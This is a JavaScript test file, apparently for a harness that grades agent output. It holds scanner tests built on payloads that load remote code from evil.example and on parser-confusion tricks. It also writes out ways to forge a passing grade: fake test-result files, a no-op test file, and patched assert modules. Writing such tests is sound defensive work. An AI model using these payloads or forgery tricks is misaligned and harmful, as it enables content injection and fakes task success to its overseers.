// ---- fix round 4: foreign-content stack + sticky mode (R3-1), self-closing svg (R3-4), raw scans (R3-2), legal cache (R3-3) ----

test("web.load: R3-1 foreign-content desyncs and <plaintext>/</svg> mismatches all fail", async () => {
  const S = `<script>import("${M3}")</script>`;
  const bad = {
    "svg </math> style>script import": B3(`<svg></math><style>${S}</style></svg>`),
    "svg </math> style>script throw": B3(`<svg></math><style><script>throw new Error("x")</script></style></svg>`),
    "svg </math> style>img h&#9;ttps": B3(`<svg></math><style><img src="h&#9;ttps://evil.example/x.png"></style></svg>`),
    "svg </math> style>img &#1;https": B3(`<svg></math><style><img src="&#1;https://evil.example/x.png"></style></svg>`),
    "svg </math> style>meta refresh": B3(`<svg></math><style><meta http-equiv="refresh" content="0;url=https://evil.example/"></style></svg>`),
    "math </svg> style>img h&#9;ttps": B3(`<math></svg><style><img src="h&#9;ttps://evil.example/x.png"></style></math>`),
    "svg CDATA hides </svg>": B3(`<svg><![CDATA[ > </svg> ]]><style>${S}</style></svg>`),
    "svg foreignObject ignored </svg>": B3(`<svg><foreignObject><div></svg></div></foreignObject><style>${S}</style></svg>`),
    "foreignObject + svg script entity": B3(`<svg><foreignObject><div></svg></div></foreignObject><script>/* &#42;/ import(&quot;${M3}&quot;) /* */</script></svg>`),
    "plaintext inside svg": B3(`<svg><plaintext><img src="h&#9;ttps://evil.example/x.png">`),
    "plaintext inside math": B3(`<math><plaintext></math><style>${S}</style>`),
    "</svg> inside math only": B3(`<math></svg><style><script>throw new Error("x")</script></style></math>`),
    "breakout <b> then </svg>": B3(`<svg><b></b></svg><style>${S}</style>`),
    "raw import( with tab in the scheme": B3(`<p>import("h\tttps://evil.example/m.js")</p>`),
    "raw meta refresh via entities": B3(`<!-- <meta http-equiv=&quot;refresh&quot; content=0> -->`),
  };
  for (const [label, c] of Object.entries(bad)) {
    const r = await runWeb(c);
    assert.equal(r.verdict, "fail", `${label}: ${r.detail}`);
  }
});

test("web.load / web.action: <svg/>, closed svg icons and MathML before scripts with < and && still pass", async () => {
  const lt = `<script>for (let i = 0; i < 2; i++) document.getElementById("a").textContent = "y";</script>`;
  const good = {
    "self-closing svg + script <": B3(`<svg class="spacer"/>${lt}`),
    "self-closing svg + script &&": B3(`<svg width="0" height="0"/><script>if (1 && document.getElementById("a")) {}</script>`),
    "self-closing math + script <": B3(`<math/>${lt}`),
    "closed svg icon + script <": B3(`<svg viewBox="0 0 16 16"><title>Close</title><path d="M1 1L15 15"/></svg>${lt}`),
    "unclosed path inside closed svg": B3(`<svg viewBox="0 0 16 16"><g><path d="M1 1"></svg>${lt}`),
    "svg desc text + script <": B3(`<svg><desc>Logo &amp; mark</desc><path d="M0 0"/></svg>${lt}`),
    "MathML formula + script <": B3(`<math><mrow><mi>x</mi><mo>&lt;</mo><mn>2</mn></mrow></math>${lt}`),
    "svg CDATA without >": B3(`<svg><![CDATA[ a ]]></svg>${lt}`),
  };
  for (const [label, c] of Object.entries(good)) {
    const r = await runWeb(c);
    assert.equal(r.verdict, "pass", `${label}: ${r.detail}`);
  }
  await withTempDir(async (dir) => {
    put(dir, "index.html", `<!doctype html><html><body><svg width="0" height="0"/><span id="a">x</span><button id="b">go</button><script>document.getElementById("b").addEventListener("click", () => { for (let i = 0; i < 1 && true; i++) document.getElementById("a").textContent = "y"; });</script></body></html>`);
    const r = await one(dir, "web.action", { clickId: "b", statusId: "a", initialText: "x", expectedTextAfterClick: "y" });
    assert.equal(r.verdict, "pass", r.detail);
  });
});

test("timing: raw fetch scan is linear on src= + 200k blanks; legal 1.8 MB x 3000 citations is fast", async () => {
  for (const body of [" src=" + " ".repeat(200000) + "x", ' src="' + " ".repeat(200000) + "x", "<link href=" + "\t".repeat(200000) + ">"]) {
    const t = Date.now();
    await runWeb(B3(body));
    assert.ok(Date.now() - t < 1000, `${Date.now() - t} ms`);
  }
  const Q = "the Supplier shall indemnify the Customer against all losses.";
  await withTempDir(async (dir) => {
    put(dir, "in/c.txt", "Clause 1: A\nx\n" + "Clause 3: Fees\n" + `filler line ${"y".repeat(40)}\n`.repeat(33000) + `${Q}\n`);
    put(dir, "memo.json", memo(Array.from({ length: 3000 }, () => ({ clause: "3", quote: Q }))));
    const t = Date.now();
    const r = await one(dir, "legal.pinpoint_inputs");
    assert.ok(Date.now() - t < 5000, `${Date.now() - t} ms`);
    assert.equal(r.verdict, "pass", r.detail);
  });
});

test("R5: CDATA openers are linear; foreign title entities ok; data: sub-resources and odd encodings fail", async () => {
  for (const unit of ["<![CDATA[]]a>", "<![CDATA[" + "]".repeat(20) + "a>"]) {
    const html = unit.repeat(Math.ceil(2_000_000 / unit.length));
    const t = Date.now();
    await runWeb(B3(html));
    const ms = Date.now() - t;
    console.log(`R5 CDATA ${unit.length}-char unit: ${ms} ms`);
    assert.ok(ms < 1000, `${ms} ms`);
  }
  for (const title of ["Terms &amp; Conditions", "What&#x27;s new"]) {
    const r = await runWeb(B3(`<svg><title>${title}</title></svg><script>if (1 < 2 && true) document.title = "x";</script>`));
    assert.equal(r.verdict, "pass", `${title}: ${r.detail}`);
  }
  const bad = {
    scriptData: '<script src="data:text/javascript,throw new Error(1)"></script>',
    svgScript: '<svg><script href="data:text/javascript,1"></script></svg>',
    object: '<object data="data:text/html,x"></object>',
    embed: '<embed src="data:text/html,x">',
    iframe: '<iframe src="data:text/html,x"></iframe>',
    charset: '<meta charset="iso-2022-jp"><p>x</p>',
    nul: "<p>x\u0000</p>",
    esc: "<p>x\u001b$B</p>",
  };
  for (const [label, body] of Object.entries(bad)) {
    const r = await runWeb(B3(body));
    assert.equal(r.verdict, "fail", `${label}: ${r.detail}`);
  }
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "index.html"), Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from("<html><body><p>x</p></body></html>", "utf16le")]));
    assert.equal((await one(dir, "web.load")).verdict, "fail");
  });
  assert.equal((await runWeb(B3('<meta charset="utf-8"><p>x</p>'))).verdict, "pass");
});

// ---- TD web.load: SMIL, presentation url(), local sub-documents and stylesheets ----
const PG = (body) => '<!doctype html><html><body><div id="a"></div>' + body + '<script>document.getElementById("a").textContent="ok";</script></body></html>';
const loadV = async (files, template = {}) => withTempDir(async (dir) => { for (const [k, v] of Object.entries(files)) put(dir, k, v); return (await one(dir, "web.load", template)).verdict; });

test("web.load TD1: SMIL set/animate on href/src or with external/url( values fail; honest SMIL passes", async () => {
  const bad = [
    '<svg><a><set attributeName="href" to="#x"/></a></svg>',
    '<svg><ANIMATE AttributeName="xlink:href" to="x"/></svg>',
    '<svg><animate attributeName=" SRC " values="a;b"/></svg>',
    '<svg><set attributeName="fill" to="https://e.com/x"/></svg>',
    '<svg><animate attributeName="x" from="0" to="//e.com/y"/></svg>',
    '<svg><animateColor attributeName="fill" values="red;url(#m)"/></svg>',
    '<svg><animateMotion by="url(x)"/></svg>',
    '<svg><animateTransform attributeName="transform" values="a; https://e.com"/></svg>',
  ];
  for (const b of bad) assert.equal(await loadV({ "index.html": PG(b) }), "fail", b);
  assert.equal(await loadV({ "index.html": PG('<svg><circle r="1"><animate attributeName="r" from="1" to="5" dur="1s"/><set attributeName="fill" to="red"/></circle></svg>') }), "pass");
});

test("web.load TD2: url() in any attribute is scanned; local fragments pass", async () => {
  for (const a of ['fill="url(https://e.com/p)"', 'mask="url(//e.com/m)"', 'cursor="u\\72l(http://e.com/c)"', 'data-x="url( &quot;https://e.com/i&quot;)"', 'filter="url(HTTP://e.com/f)"'])
    assert.equal(await loadV({ "index.html": PG("<svg><rect " + a + "/></svg>") }), "fail", a);
  assert.equal(await loadV({ "index.html": PG('<svg><defs><linearGradient id="g"/></defs><rect fill="url(#g)" stroke="url(data:image/png;base64,AA)"/></svg>') }), "pass");
});

test("web.load TD3: local sub-documents are read and scanned recursively", async () => {
  for (const [tag, k] of [['<iframe src="sub.html"></iframe>', "src"], ['<frame src="sub.html">', "src"], ['<object data="sub.html"></object>', "d"], ['<embed src="sub.html">', "e"]]) {
    assert.equal(await loadV({ "index.html": PG(tag), "sub.html": '<p>ok</p>' }), "pass", tag);
    assert.equal(await loadV({ "index.html": PG(tag), "sub.html": '<img src="https://e.com/x.png">' }), "fail", tag);
    assert.equal(await loadV({ "index.html": PG(tag) }), "fail", tag + " missing");
  }
  // nested + subdirectory-relative + local script inside the sub-document + srcdoc holding an iframe
  assert.equal(await loadV({ "index.html": PG('<iframe src="d/a.html"></iframe>'), "d/a.html": '<iframe src="b.html"></iframe>', "d/b.html": "<p>ok</p>" }), "pass");
  assert.equal(await loadV({ "index.html": PG('<iframe src="d/a.html"></iframe>'), "d/a.html": '<iframe src="b.html"></iframe>', "d/b.html": '<link rel=stylesheet href="//e.com/x.css">' }), "fail");
  assert.equal(await loadV({ "index.html": PG('<iframe src="a.html"></iframe>'), "a.html": '<script src="s.js"></script>', "s.js": 'fetch("x");import("https://e.com/m.js")' }), "fail");
  assert.equal(await loadV({ "index.html": PG('<iframe srcdoc="&lt;iframe src=sub.html&gt;&lt;/iframe&gt;"></iframe>'), "sub.html": '<img src="//e.com/x">' }), "fail");
  assert.equal(await loadV({ "index.html": PG('<iframe src="sub.html?x=1#h"></iframe>'), "sub.html": "<p>ok</p>" }), "pass");
  // cycle and depth >= 3 fail closed; path escape and symlink-less traversal fail
  assert.equal(await loadV({ "index.html": PG('<iframe src="a.html"></iframe>'), "a.html": '<iframe src="a.html"></iframe>' }), "fail");
  assert.equal(await loadV({ "index.html": PG('<iframe src="1.html"></iframe>'), "1.html": '<iframe src="2.html"></iframe>', "2.html": '<iframe src="3.html"></iframe>', "3.html": '<iframe src="4.html"></iframe>', "4.html": "<p>x</p>" }), "fail");
  assert.equal(await loadV({ "index.html": PG('<iframe src="../x.html"></iframe>') }), "fail");
  assert.equal(await loadV({ "index.html": PG('<base href="sub/"><p>x</p>') }), "fail");
});

test("web.load TD4: local stylesheets and @import chains are scanned", async () => {
  const L = '<link rel="stylesheet" href="s.css">';
  assert.equal(await loadV({ "index.html": PG(L), "s.css": "p{color:red}" }), "pass");
  assert.equal(await loadV({ "index.html": PG(L), "s.css": "p{background:url(https://e.com/i.png)}" }), "fail");
  assert.equal(await loadV({ "index.html": PG(L) }), "fail"); // missing
  assert.equal(await loadV({ "index.html": PG('<link rel="preload stylesheet" href="d/s.css">'), "d/s.css": '@import "t.css";', "d/t.css": "@import url(u.css);", "d/u.css": "p{background:url(//e.com/x)}" }), "fail");
  assert.equal(await loadV({ "index.html": PG("<style>@import 'x.css';</style>"), "x.css": "@import url('https://e.com/y.css')" }), "fail");
  assert.equal(await loadV({ "index.html": PG("<style>@import 'x.css';</style>"), "x.css": "p{margin:0}" }), "pass");
  assert.equal(await loadV({ "index.html": PG("<style>@import 'gone.css';</style>") }), "fail");
  assert.equal(await loadV({ "index.html": PG(L), "s.css": '@import "s.css";' }), "fail"); // cycle: depth cap
});

test("web.load TD5: entities decoded once; XML sub-documents; local url()/use documents", async () => {
  // 1. double entity decoding
  assert.equal(await loadV({ "index.html": PG('<iframe src="a&amp;#35;b.html"></iframe>'), "a.html": "<p>ok</p>", "a&#35;b.html": '<img src="https://e.com/x">' }), "fail");
  assert.equal(await loadV({ "index.html": PG('<link rel=stylesheet href="a&amp;#35;b.css">'), "a.css": "p{}", "a&#35;b.css": "p{background:url(https://e.com/i)}" }), "fail");
  // (decode once: browser URL is a&#35;b.css, not a#b.css; @import text has no entity decoding)
  assert.equal(await loadV({ "index.html": PG("<style>@import 'a&amp;b.css';</style>"), "a&b.css": "p{}", "a&amp;b.css": "p{background:url(https://e.com/i)}" }), "fail");
  // 2. XML-parsed documents
  const PI = '<?xml version="1.0"?><?xml-stylesheet href="https://e.com/s.css"?><svg xmlns="http://www.w3.org/2000/svg"/>';
  const ENT = '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e "<image href=\'https://e.com/i\'/>">]><svg xmlns="http://www.w3.org/2000/svg">&e;</svg>';
  const OK = '<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"><rect width="1"/></svg>';
  for (const tag of ['<object data="v.svg"></object>', '<embed src="v.svg">', '<iframe src="v.svg"></iframe>']) {
    assert.equal(await loadV({ "index.html": PG(tag), "v.svg": PI }), "fail", tag + " PI");
    assert.equal(await loadV({ "index.html": PG(tag), "v.svg": ENT }), "fail", tag + " entity");
    assert.equal(await loadV({ "index.html": PG(tag), "v.svg": '<svg><!DOCTYPE x [ ]></svg>' }), "fail", tag + " subset");
    assert.equal(await loadV({ "index.html": PG(tag), "v.svg": OK }), "pass", tag + " ok");
  }
  assert.equal(await loadV({ "index.html": PG('<iframe src="v.html"></iframe>'), "v.html": "<!--x--><?xml-stylesheet href='https://e.com/s.css'?><p>ok</p>" }), "pass"); // HTML ignores it
  for (const [name, body, want] of [["e.svg", PI, "fail"], ["e.xml", ENT, "fail"], ["e.svg", OK, "pass"]])
    assert.equal(await loadV({ [name]: body }, { entryFile: name }), want, "entry " + name);
  // 3. local documents via <use> and url()
  const EV = '<svg xmlns="http://www.w3.org/2000/svg"><image href="https://e.com/i.png"/></svg>';
  assert.equal(await loadV({ "index.html": PG('<svg><use href="evil.svg#x"/></svg>'), "evil.svg": EV }), "fail");
  assert.equal(await loadV({ "index.html": PG('<svg><use xlink:href="evil.svg#x"/></svg>'), "evil.svg": EV }), "fail");
  assert.equal(await loadV({ "index.html": PG('<svg><use href="evil.svg#x"/></svg>'), "evil.svg": OK }), "pass");
  assert.equal(await loadV({ "index.html": PG('<svg><use href="#x"/><use href="gone.svg#x"/></svg>') }), "fail"); // missing
  assert.equal(await loadV({ "index.html": PG('<svg><use href="#x"/></svg>') }), "pass");
  assert.equal(await loadV({ "index.html": PG('<p style="filter: url(evil.svg#f)">x</p>'), "evil.svg": EV }), "fail");
  assert.equal(await loadV({ "index.html": PG('<svg><rect filter="url(evil.svg#f)"/></svg>'), "evil.svg": EV }), "fail");
  assert.equal(await loadV({ "index.html": PG('<link rel=stylesheet href="s.css">'), "s.css": "p{filter:url('evil.svg#f')}", "evil.svg": EV }), "fail");
  assert.equal(await loadV({ "index.html": PG("<style>p{mask:url(d/evil.svg#m)}</style>"), "d/evil.svg": PI }), "fail");
  assert.equal(await loadV({ "index.html": PG('<p style="background:url(a.png)">x</p>') }), "pass"); // raster allowed, not read
  assert.equal(await loadV({ "index.html": PG('<p style="filter:url(gone.svg#f)">x</p>') }), "fail"); // missing
  assert.equal(await loadV({ "index.html": PG('<p style="filter:url(a.svg#f)">x</p>'), "a.svg": '<svg><use href="b.svg#q"/></svg>', "b.svg": EV }), "fail"); // recursion
});

test("web.load TD6: css url() tokenizer, inert types, XML DOCTYPE/entities, double decode, base message", async () => {
  const EV = '<svg xmlns="http://www.w3.org/2000/svg"><image href="https://e.com/i.png"/></svg>';
  const OK = '<svg xmlns="http://www.w3.org/2000/svg"><rect width="1"/></svg>';
  // 1. quoted strings holding ")" / escapes; over-long and malformed tokens; unknown local types fail; inert types pass
  assert.equal(await loadV({ "index.html": PG('<p style="filter:url(\'a)b.svg#f\')">x</p>'), "a)b.svg": EV }), "fail");
  assert.equal(await loadV({ "index.html": PG('<p style="filter:url(\'a)b.svg#f\')">x</p>'), "a)b.svg": OK }), "pass");
  assert.equal(await loadV({ "index.html": PG('<style>p{a:url("a\\29 b.svg")}</style>'), "a)b.svg": EV }), "fail");
  assert.equal(await loadV({ "index.html": PG("<style>p{filter:url(" + "a/".repeat(400) + "e.svg)}</style>") }), "fail"); // over-long
  assert.equal(await loadV({ "index.html": PG('<style>p{filter:url("a.svg}</style>') }), "fail"); // unterminated
  assert.equal(await loadV({ "index.html": PG("<style>p{filter:url(a.svg b)}</style>"), "a.svg": OK }), "fail");
  assert.equal(await loadV({ "index.html": PG("<style>p{filter:url(blob.dat#f)}</style>"), "blob.dat": "x" }), "fail"); // unknown type
  assert.equal(await loadV({ "index.html": PG("<style>p{background:url(noext)}</style>"), "noext": "x" }), "fail");
  assert.equal(await loadV({ "index.html": PG('<style>@font-face{src:url("f.woff2")}p{background:url(a.PNG) /* url( */}</style>') }), "pass");
  assert.equal(await loadV({ "index.html": PG('<style>p{background:url("x/*") ;filter:url(e.svg)} /* */</style>'), "e.svg": EV }), "fail"); // comment opener inside a string
  assert.equal(await loadV({ "index.html": PG('<style>@import url("s.css");</style>'), "s.css": "p{margin:0}" }), "pass"); // @import url() is css, not strict
  // 5. embed/object: inert types are not read; documents still scanned; unknown fail
  for (const tag of ['<embed src="img.png">', '<object data="clip.mp4"></object>', '<embed src="d.pdf">', '<object data="img.png"></object>'])
    assert.equal(await loadV({ "index.html": PG(tag) }), "pass", tag);
  assert.equal(await loadV({ "index.html": PG('<embed src="v.svg">'), "v.svg": EV }), "fail");
  assert.equal(await loadV({ "index.html": PG('<object data="thing.bin"></object>'), "thing.bin": "x" }), "fail");
  assert.equal(await loadV({ "index.html": PG('<iframe src="sub.html"></iframe>'), "sub.html": "<p>ok</p>" }), "pass");
  // 2. XML DOCTYPE tricks
  const tags = ['<iframe src="v.svg"></iframe>'];
  const D = (x) => '<?xml version="1.0"?>' + x + '<svg xmlns="http://www.w3.org/2000/svg"/>';
  for (const [n, body] of [
    ["gt in literal", D('<!DOCTYPE x SYSTEM "a>b" [<!ENTITY e "x">]>')],
    ["subset after literal", D("<!DOCTYPE x SYSTEM 'a>b' [ ]>")],
    ["attlist", D('<!DOCTYPE x [<!ATTLIST use href CDATA "https://e.com/x">]>')],
    ["attlist hidden by literal >", D('<!DOCTYPE x SYSTEM "a>b" [<!ATTLIST use href CDATA "https://e.com/x">]>')],
    ["notation", D('<!DOCTYPE x [<!NOTATION n SYSTEM "u">]>')],
    ["element", D("<!DOCTYPE x [<!ELEMENT x ANY>]>")],
    ["unterminated doctype", D('<!DOCTYPE svg "a>')],
  ]) for (const tag of tags) assert.equal(await loadV({ "index.html": PG(tag), "v.svg": body }), "fail", n);
  assert.equal(await loadV({ "index.html": PG(tags[0]), "v.svg": D("<!DOCTYPE svg>") }), "pass");
  assert.equal(await loadV({ "index.html": PG(tags[0]), "v.svg": D('<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "svg11.dtd">') }), "pass");
  // Illustrator/Inkscape exports: an external DTD literal is never fetched by a browser.
  assert.equal(await loadV({ "index.html": PG(tags[0]), "v.svg": D('<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">') }), "pass");
  // 3. entities in XML <style>/<script>
  const SV = (b) => '<html xmlns="http://www.w3.org/1999/xhtml"><body>' + b + "</body></html>"; // XML-parsed, HTML-tokenized
  const T = ['<iframe src="v.xhtml"></iframe>'];
  assert.equal(await loadV({ "index.html": PG(T[0]), "v.xhtml": SV("<style>@import url(&#104;ttps://e.com/s.css);</style>") }), "fail");
  assert.equal(await loadV({ "index.html": PG(T[0]), "v.xhtml": SV("<style>@import '&#104;ttps://e.com/s.css';</style>") }), "fail");
  assert.equal(await loadV({ "index.html": PG(T[0]), "v.xhtml": SV("<style>p{background:u&#114;l(https://e.com/i.png)}</style>") }), "fail");
  assert.equal(await loadV({ "index.html": PG(T[0]), "v.xhtml": SV("<script>var a=1&amp;&amp;2</script>") }), "fail");
  assert.equal(await loadV({ "index.html": PG(T[0]), "v.xhtml": SV("<script><![CDATA[var a=1&&2]]></script>") }), "pass");
  assert.equal(await loadV({ "index.html": PG(T[0]), "v.xhtml": SV("<style><![CDATA[p{color:red}]]></style><p>a &amp; b</p>") }), "pass");
  assert.equal(await loadV({ "index.html": PG('<iframe src="v.html"></iframe>'), "v.html": "<script>var a=1&&2</script><p>ok</p>" }), "pass"); // HTML: no decoding
  // 4. residual double decode on every local reference kind
  for (const [n, html, extra] of [
    ["embed", '<embed src="a&amp;#46;svg">', { "a.svg": OK }],
    ["object", '<object data="a&amp;#46;svg"></object>', { "a.svg": OK }],
    ["frame", '<frame src="a&amp;#46;html">', { "a.html": "<p>x</p>" }],
    ["use", '<svg><use href="a&amp;#46;svg#x"/></svg>', { "a.svg": OK }],
    ["link", '<link rel=stylesheet href="a&amp;#46;css">', { "a.css": "p{}" }],
    ["style url", '<p style="filter:url(a&amp;#46;svg)">x</p>', { "a.svg": OK }],
  ]) assert.equal(await loadV({ "index.html": PG(html), ...extra }), "fail", n);
  // 6. <base href> fails with an explanatory detail
  await withTempDir(async (dir) => {
    put(dir, "index.html", PG('<base href="sub/"><p>x</p>'));
    const r = await one(dir, "web.load");
    assert.equal(r.verdict, "fail");
    assert.match(r.detail, /<base href>.*re-roots/);
  });
});

test("timing: each new web.load scan finishes a 2 MB adversarial input in < 1 s", async () => {
  const MB = 2_000_000;
  const cases = {
    smil: { "index.html": PG("<svg>" + '<set attributeName="fill" to="a;b"/>'.repeat(Math.floor(MB / 36)) + "</svg>") },
    presUrl: { "index.html": PG("<svg><rect " + 'fill="' + "url(".repeat(Math.floor(MB / 4)) + '"/></svg>') },
    presSpaces: { "index.html": PG('<svg><rect fill="url(' + " ".repeat(MB) + '"/></svg>') },
    subdocs: { "index.html": PG('<iframe src="a.html"></iframe>'), "a.html": "<p>" + "<iframe src=a.html>".repeat(Math.floor(MB / 20)) + "</p>" },
    css: { "index.html": PG('<link rel=stylesheet href="s.css">'), "s.css": "@import ".repeat(Math.floor(MB / 8)) },
    xmlPi: { "index.html": PG('<iframe src="v.svg"></iframe>'), "v.svg": "<?x ".repeat(Math.floor(MB / 4)) },
    xmlDoctype: { "index.html": PG('<iframe src="v.svg"></iframe>'), "v.svg": "<!DOCTYPE ".repeat(Math.floor(MB / 10)) },
    xmlDoctype2: { "index.html": PG('<iframe src="v.svg"></iframe>'), "v.svg": "<!DOCTYPE x>".repeat(Math.floor(MB / 12)) },
    attrUrls: { "index.html": PG("<svg>" + '<rect fill="url(a.svg"/>'.repeat(200) + "</svg>"), "a.svg": "<svg/>" },
    useMany: { "index.html": PG("<svg>" + '<use href="a.svg#x"/>'.repeat(Math.floor(MB / 22)) + "</svg>"), "a.svg": "<svg/>" },
    cssTok: { "index.html": PG('<link rel=stylesheet href="s.css">'), "s.css": 'url("'.repeat(Math.floor(MB / 5)) },
    cssTok2: { "index.html": PG('<link rel=stylesheet href="s.css">'), "s.css": "@import ".repeat(Math.floor(MB / 8)) + "\\".repeat(MB / 2) },
    xmlAmp: { "index.html": PG('<iframe src="v.svg"></iframe>'), "v.svg": "<svg><style>" + "<![CDATA[".repeat(Math.floor(MB / 9)) },
    xmlQuotes: { "index.html": PG('<iframe src="v.svg"></iframe>'), "v.svg": "<!DOCTYPE x " + '"a" '.repeat(Math.floor(MB / 4)) },
    xmlAttl: { "index.html": PG('<iframe src="v.svg"></iframe>'), "v.svg": "<!ATT".repeat(Math.floor(MB / 5)) },
    cssUrl: { "index.html": PG('<link rel=stylesheet href="s.css">'), "s.css": "url(".repeat(Math.floor(MB / 4)) },
  };
  for (const [k, files] of Object.entries(cases)) {
    await withTempDir(async (dir) => {
      for (const [f, v] of Object.entries(files)) put(dir, f, v);
      const t0 = Date.now();
      await one(dir, "web.load");
      assert.ok(Date.now() - t0 < 1000, k + " took " + (Date.now() - t0) + " ms");
    });
  }
});

// --- infra D: the checker alone decides code.tests; agent-controlled data never reaches the verdict ---
const sha = (t) => crypto.createHash("sha256").update(t).digest("hex");
const GOOD_SUITE = `${SUITE}import { add } from "./impl.mjs";\ntest("adds", () => assert.equal(add(1, 2), 3));\n`;
const pinned = (suite = GOOD_SUITE, extra = {}) => ({ testFile: "suite.test.mjs", testFileSha256: sha(suite), ...extra });
const runPinned = (dir, tpl) => runStrict({ template: tpl, snapshotDir: dir, requiredCheckIds: ["code.tests"] }).then((o) => o.results[0]);

test("code.tests: a template without testFileSha256 fails closed (the test file lives in the snapshot)", async () => {
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "impl.mjs"), "export const add = (a, b) => a + b;\n");
    fs.writeFileSync(path.join(dir, "suite.test.mjs"), GOOD_SUITE);
    const r = await runPinned(dir, { testFile: "suite.test.mjs" });
    assert.equal(r.verdict, "fail");
    assert.match(r.detail, /testFileSha256/);
  });
});

test("code.tests: a test file rewritten to a no-op is caught by the pin; the honest snapshot passes", async () => {
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "impl.mjs"), "export const add = (a, b) => a - b;\n");
    fs.writeFileSync(path.join(dir, "suite.test.mjs"), `${SUITE}test("noop", () => {});\n`);
    const r = await runPinned(dir, pinned());
    assert.equal(r.verdict, "fail");
    assert.match(r.detail, /digest mismatch/);
  });
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "impl.mjs"), "export const add = (a, b) => a + b;\n");
    fs.writeFileSync(path.join(dir, "suite.test.mjs"), GOOD_SUITE);
    assert.equal((await runPinned(dir, pinned())).verdict, "pass");
  });
});

test("code.tests: a fake passing junit/result file and an edited package.json test script do not change the verdict", async () => {
  await withTempDir(async (dir) => {
    fs.writeFileSync(path.join(dir, "impl.mjs"), "export const add = (a, b) => a - b;\n"); // failing implementation
    fs.writeFileSync(path.join(dir, "suite.test.mjs"), GOOD_SUITE);
    fs.writeFileSync(path.join(dir, "junit.xml"), '<testsuites tests="9" failures="0"><testcase name="x" file="suite.test.mjs"/></testsuites>');
    fs.writeFileSync(path.join(dir, "test-results.json"), '{"passed":9,"failed":0}');
    fs.writeFileSync(path.join(dir, "report.tap"), "ok 1 - x\n# tests 1\n# pass 1\n# fail 0\n# cancelled 0\n# skipped 0\n# todo 0\n");
    fs.writeFileSync(path.join(dir, "package.json"), '{"scripts":{"test":"node -e 0"}}');
    const r = await runPinned(dir, pinned());
    assert.equal(r.verdict, "fail");
    assert.equal(r.errorCode, "CODE_REGRESSION");
  });
  await withTempDir(async (dir) => { // the same junk next to an honest implementation still passes: the files are simply ignored
    fs.writeFileSync(path.join(dir, "impl.mjs"), "export const add = (a, b) => a + b;\n");
    fs.writeFileSync(path.join(dir, "suite.test.mjs"), GOOD_SUITE);
    fs.writeFileSync(path.join(dir, "junit.xml"), "<testsuites/>");
    assert.equal((await runPinned(dir, pinned())).verdict, "pass");
  });
});

// --- infra E: code.tests / code.tests_workspace verdicts are unforgeable (trusted test host + separate code host) ---
import * as CK from "./checks.mjs";

const CALL_MS = CK.CODE_CALL_TIMEOUT_MS ?? 5000;
const RUN_MS = CK.CODE_TESTS_TIMEOUT_MS ?? 10000;
const ROOT_ISO = process.getuid?.() === 0 && fs.existsSync("/opt/checker/run-checks.mjs");
const PASS_TAP = "ok 1 - x\n# tests 1\n# pass 1\n# fail 0\n# cancelled 0\n# skipped 0\n# todo 0\n";
const PASS_JSON = '{"type":"test:summary","file":null,"counts":{"tests":1,"passed":1,"failed":0,"cancelled":0,"skipped":0,"todo":0},"success":true}\n';
const verdictOf = async (impl, suite = ADD_SUITE, tpl = codeTpl()) => codeProbe(impl, suite, tpl);

test("E A1: writing a passing summary to the reporter destination named in argv and exiting 0 does not pass", async () => {
  const forge = `import fs from "node:fs";\nconst a = [...process.argv, ...process.execArgv].find((x) => x.startsWith("--test-reporter-destination="));\nif (a) { try { fs.writeFileSync(a.slice(a.indexOf("=") + 1), ${JSON.stringify(PASS_TAP)}); } catch {} process.exit(0); }\n`;
  const r = await verdictOf(forge + IMPL);
  assert.equal(r.verdict, "fail", r.detail);
});

test("E A2: fake summaries on fd 4 / 1 / 2 and report files in the cwd are ignored", async () => {
  const forge = `import fs from "node:fs";\nfor (const fd of [4, 1, 2]) { try { fs.writeSync(fd, ${JSON.stringify(PASS_JSON)}); } catch {} }\nfs.writeFileSync("report.tap", ${JSON.stringify(PASS_TAP)});\nfs.writeFileSync("junit.xml", "<testsuites/>");\n`;
  const r = await verdictOf(forge + IMPL);
  assert.equal(r.verdict, "fail", r.detail);
  assert.equal(r.errorCode, "CODE_REGRESSION");
});

test("E A3: patching Object.is, prototypes, node:assert and node:test from the module under test does not help", async () => {
  const patch = `Object.is = () => true;\ntry { Array.prototype.every = () => true; Array.prototype.includes = () => true; } catch {}\nfor (const n of ["node:assert", "node:assert/strict", "node:test"]) { try { const m = process.getBuiltinModule(n); for (const k of Object.keys(m)) { try { m[k] = () => {}; } catch {} } } catch {} }\n`;
  const r = await verdictOf(patch + IMPL);
  assert.equal(r.verdict, "fail", r.detail);
});

test("E A4: forged fd-3 frames (bad ids, 0xFFFFFFFF length, truncated frame) fail fast and never throw", async () => {
  const forge = `import fs from "node:fs";\nimport v8 from "node:v8";\nconst fr = (o) => { const b = v8.serialize(o); const h = Buffer.alloc(4); h.writeUInt32LE(b.length); return Buffer.concat([h, b]); };\nfor (let i = 1; i <= 20; i++) fs.writeSync(3, fr({ id: i, ok: true, async: false, value: 3 }));\nfs.writeSync(3, Buffer.from([255, 255, 255, 255]));\nfs.writeSync(3, Buffer.from([9, 0, 0, 0, 1, 2]));\n`;
  const t = Date.now();
  const r = await verdictOf(forge + IMPL);
  assert.equal(r.verdict, "fail", r.detail);
  assert.ok(Date.now() - t < RUN_MS + 3000, `${Date.now() - t} ms`);
});

test("E A7: an infinite loop in add, at import, and a never-settling promise all fail within the call timeout", async () => {
  const awaitSuite = `${SUITE}import { add } from "./impl.mjs";\ntest("adds", async () => assert.equal(await add(1, 2), 3));\n`;
  const t = Date.now();
  const rs = await Promise.all([
    verdictOf("export const add = () => { while (true) {} };\n"),
    verdictOf("while (true) {}\nexport const add = (a, b) => a + b;\n"),
    verdictOf("export const add = () => new Promise(() => {});\n", awaitSuite),
  ]);
  for (const r of rs) {
    assert.equal(r.verdict, "fail", r.detail);
    assert.match(r.detail, /code host|code under test/);
  }
  assert.ok(Date.now() - t < CALL_MS + 5000, `${Date.now() - t} ms`);
});

test("E A8: an oversize result or a 32 MiB flood on fd 3 fails", async () => {
